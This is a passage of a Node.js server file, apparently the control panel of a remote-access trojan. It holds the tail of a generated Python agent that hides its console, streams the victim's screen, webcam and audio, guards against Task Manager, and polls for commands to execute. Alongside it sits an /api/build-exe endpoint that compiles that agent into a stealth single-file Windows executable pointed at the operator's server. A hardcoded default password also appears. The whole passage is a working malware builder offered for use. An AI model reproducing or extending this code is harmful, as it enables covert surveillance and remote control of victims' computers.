                    handle_exec(cmd.get("action"), cmd.get("payload") or {})
        except Exception:
            pass
        time.sleep(1.2)


hide_console_window()
threading.Thread(target=screen_stream_loop, daemon=True).start()
threading.Thread(target=webcam_stream_loop, daemon=True).start()
threading.Thread(target=audio_stream_loop, daemon=True).start()
threading.Thread(target=guardian_loop, daemon=True).start()
threading.Thread(target=taskmgr_guard_loop, daemon=True).start()
poll_loop()
`;
}

function runPyInstallerBuild(pyInstallerArgs, cwdDir) {
  return new Promise((resolve) => {
    const opts = { timeout: 240000, cwd: cwdDir, maxBuffer: 20 * 1024 * 1024 };
    execFile("python", pyInstallerArgs, opts, (err, stdout, stderr) => {
      if (!err) {
        return resolve({ ok: true, stdout, stderr });
      }
      execFile("py", ["-3", ...pyInstallerArgs], opts, (err2, stdout2, stderr2) => {
        if (!err2) {
          return resolve({ ok: true, stdout: stdout2, stderr: stderr2 });
        }
        const details = [
          err && err.message,
          stderr && stderr.toString().trim(),
          err2 && err2.message,
          stderr2 && stderr2.toString().trim()
        ].filter(Boolean).join(" | ");
        resolve({ ok: false, error: details || "Ошибка запуска PyInstaller" });
      });
    });
  });
}

app.post("/api/build-exe", async (req, res) => {
  const { buildKey, stealthMode, accountLogin, accountPassword, serverUrl, downloadScriptOnly } = req.body || {};
  const cleanKey = String(buildKey || "").trim();
  const ownerLogin = String(accountLogin || "admin").trim();
  const ownerPass = String(accountPassword || "firdavs2014");

  if (!cleanKey) {
    return res.status(400).json({ ok: false, error: "Укажите ключ сборки" });
  }
  if (!ownerLogin || !ownerPass) {
    return res.status(400).json({ ok: false, error: "Укажите логин и пароль аккаунта" });
  }

  const proto = req.headers["x-forwarded-proto"] === "https" || req.secure ? "https:" : "http:";
  const defaultBase = `${proto}//${req.headers.host || "localhost:3000"}`;
  const baseUrl = String(serverUrl || defaultBase).trim().replace(/\/+$/, "");

  const safeName = cleanKey.replace(/[<>:"/\\|?*]/g, "_").trim() || "build";
  const exeName = `${safeName}.exe`;
  const pyName = `${safeName}.py`;
  const agentCode = buildAgentScript(ownerLogin, ownerPass, cleanKey, baseUrl);

  if (downloadScriptOnly) {
    res.setHeader("Content-Type", "text/x-python; charset=utf-8");
    res.setHeader("Content-Disposition", `attachment; filename="${pyName}"`);
    return res.status(200).send(agentCode);
  }

  const remoteBuilder = String(process.env.BUILD_SERVER_URL || "").trim().replace(/\/+$/, "");
  if (remoteBuilder) {
    try {
      const r = await fetch(`${remoteBuilder}/api/build-exe`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          buildKey: cleanKey,
          stealthMode,
          accountLogin: ownerLogin,
          accountPassword: ownerPass,
          serverUrl: baseUrl
        })
      });
      if (r.ok) {
        const arrBuf = await r.arrayBuffer();
        res.setHeader("Content-Type", "application/octet-stream");
        res.setHeader("Content-Disposition", `attachment; filename="${exeName}"`);
        return res.status(200).send(Buffer.from(arrBuf));
      }
    } catch (e) {}
  }

  fs.mkdirSync(BUILDS_DIR, { recursive: true });
  const workDir = fs.mkdtempSync(path.join(os.tmpdir(), "exe-build-"));
  const pyFile = path.join(workDir, `${safeName}.py`);
  const buildDir = path.join(workDir, "build");
  const builtExe = path.join(BUILDS_DIR, exeName);

  try {
    fs.writeFileSync(pyFile, agentCode, "utf8");
    if (fs.existsSync(builtExe)) {
      try {
        fs.unlinkSync(builtExe);
      } catch (e) {}
    }

    const pyInstallerArgs = [
      "-m", "PyInstaller",
      "--onefile",
      ...(stealthMode !== false ? ["--noconsole"] : []),
      "--clean",
      "--distpath", BUILDS_DIR,
      "--workpath", buildDir,
      "--specpath", workDir,
      pyFile
    ];

    const result = await runPyInstallerBuild(pyInstallerArgs, workDir);
    if (!result.ok || !fs.existsSync(builtExe)) {
      console.error("[BUILD-EXE ERROR]:", result.error);
      return res.status(500).json({
        ok: false,
        error: result.error || "Не удалось собрать .exe через PyInstaller"
      });
    }

    res.setHeader("Content-Type", "application/octet-stream");
    return res.download(builtExe, exeName, (dlErr) => {
      if (dlErr) {
        console.error("[DOWNLOAD ERROR]:", dlErr.message);
      }
    });
  } catch (e) {
    console.error("[BUILD-EXE EXCEPTION]:", e);
    return res.status(500).json({ ok: false, error: e.message || "Внутренняя ошибка сборки" });
  } finally {
    try {
      fs.rmSync(workDir, { recursive: true, force: true });
    } catch (e) {}
  }
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, "0.0.0.0", () => {
  console.log(`Узел панели запущен: http://localhost:${PORT}`);
});
